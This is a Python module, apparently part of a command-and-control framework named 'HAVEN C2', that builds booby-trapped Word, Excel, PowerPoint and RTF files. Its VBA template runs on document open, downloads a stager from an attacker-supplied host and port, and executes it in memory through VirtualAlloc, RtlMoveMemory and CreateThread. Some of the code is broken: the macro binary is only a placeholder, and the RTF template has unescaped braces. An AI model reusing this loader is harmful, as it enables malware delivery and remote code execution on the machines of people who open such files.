"""
Office Generator — Generate Office document payloads
"""

import os
import base64
import zipfile
import xml.etree.ElementTree as ET
from typing import Dict, List, Optional, Any, Tuple
from dataclasses import dataclass, field

import sys
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from .stager import StagerConfig


@dataclass
class OfficeConfig(StagerConfig):
    """Office configuration"""
    lhost: str = "127.0.0.1"
    lport: int = 80
    document_type: str = "docx"  # docx, xlsx, pptx
    use_vba: bool = True
    use_rtf: bool = False


class OfficeGenerator:
    """
    Generate Office document payloads
    
    Methods:
    - Word DOCX with VBA
    - Excel XLSX with VBA
    - PowerPoint PPTX with VBA
    - RTF with VBA
    """
    
    def __init__(self, config: Optional[OfficeConfig] = None):
        self.config = config or OfficeConfig()
        self._ensure_output_dir()
    
    def _ensure_output_dir(self):
        os.makedirs(self.config.output_dir, exist_ok=True)
    
    def generate(self, config: Optional[OfficeConfig] = None) -> Tuple[str, bytes]:
        """
        Generate an Office document payload
        
        Args:
            config: Override configuration
            
        Returns:
            (filename, content) tuple
        """
        if config:
            self.config = config
        
        if self.config.use_rtf:
            return self._generate_rtf()
        else:
            return self._generate_docx()
    
    def _generate_docx(self) -> Tuple[str, bytes]:
        """Generate DOCX with VBA"""
        # Create a minimal DOCX with VBA
        vba_code = self._get_vba_code()
        
        # Create zip structure
        import io
        zip_buffer = io.BytesIO()
        
        with zipfile.ZipFile(zip_buffer, 'w', zipfile.ZIP_DEFLATED) as zf:
            # [Content_Types].xml
            zf.writestr('[Content_Types].xml', self._get_content_types())
            
            # _rels/.rels
            zf.writestr('_rels/.rels', self._get_rels())
            
            # word/vbaProject.bin (simplified)
            zf.writestr('word/vbaProject.bin', b'VBA_PROJECT_PLACEHOLDER')
            
            # word/vbaData.xml
            zf.writestr('word/vbaData.xml', self._get_vba_data())
            
            # word/document.xml
            zf.writestr('word/document.xml', self._get_document_xml())
            
            # word/_rels/document.xml.rels
            zf.writestr('word/_rels/document.xml.rels', self._get_document_rels())
        
        content = zip_buffer.getvalue()
        filename = f"stager.{self.config.document_type}"
        filepath = os.path.join(self.config.output_dir, filename)
        with open(filepath, 'wb') as f:
            f.write(content)
        
        return filename, content
    
    def _generate_rtf(self) -> Tuple[str, bytes]:
        """Generate RTF with VBA"""
        vba_code = self._get_vba_code()
        
        rtf = f'''
{{\\rtf1\\ansi\\deff0
{\\fonttbl{{\\f0\\fnil\\fcharset0 Arial;}}}
\\viewkind4\\uc1\\pard\\lang1033\\f0\\fs20
This document contains embedded VBA.

{\\vba
{vba_code}
}}
}}
'''
        return "stager.rtf", rtf.encode()
    
    def _get_vba_code(self) -> str:
        """Get VBA code for Office"""
        lhost = self.config.lhost
        lport = self.config.lport
        
        return f'''
Private Declare PtrSafe Function VirtualAlloc Lib "kernel32" (ByVal lpAddress As LongPtr, ByVal dwSize As LongPtr, ByVal flAllocationType As Long, ByVal flProtect As Long) As LongPtr
Private Declare PtrSafe Function CreateThread Lib "kernel32" (ByVal lpThreadAttributes As Long, ByVal dwStackSize As LongPtr, ByVal lpStartAddress As LongPtr, ByVal lpParameter As LongPtr, ByVal dwCreationFlags As Long, lpThreadId As Long) As LongPtr
Private Declare PtrSafe Function RtlMoveMemory Lib "kernel32" (ByVal lDest As LongPtr, ByRef lSource As Any, ByVal lLength As Long) As LongPtr

Sub Document_Open()
    ExecutePayload
End Sub

Sub AutoOpen()
    ExecutePayload
End Sub

Sub Workbook_Open()
    ExecutePayload
End Sub

Sub ExecutePayload()
    Dim url As String: url = "http://{lhost}:{lport}/beacon/stager"
    Dim xmlhttp As Object: Set xmlhttp = CreateObject("MSXML2.XMLHTTP")
    xmlhttp.Open "GET", url, False
    xmlhttp.Send
    Dim payload As Variant: payload = xmlhttp.responseBody
    
    Dim buffer As LongPtr: buffer = VirtualAlloc(0, UBound(payload) + 1, &H3000, &H40)
    Call RtlMoveMemory(buffer, VarPtr(payload(0)), UBound(payload) + 1)
    Call CreateThread(0, 0, buffer, 0, 0, 0)
End Sub
'''
    
    def _get_content_types(self) -> str:
        return '''<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
</Types>'''
    
    def _get_rels(self) -> str:
        return '''<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>'''
    
    def _get_vba_data(self) -> str:
        return '''<vbaData xmlns="http://schemas.microsoft.com/office/2006/word/vbaData"/>'''
    
    def _get_document_xml(self) -> str:
        return '''<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    <w:p><w:r><w:t>HAVEN C2 Payload</w:t></w:r></w:p>
  </w:body>
</w:document>'''
    
    def _get_document_rels(self) -> str:
        return '''<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/>
</Relationships>'''
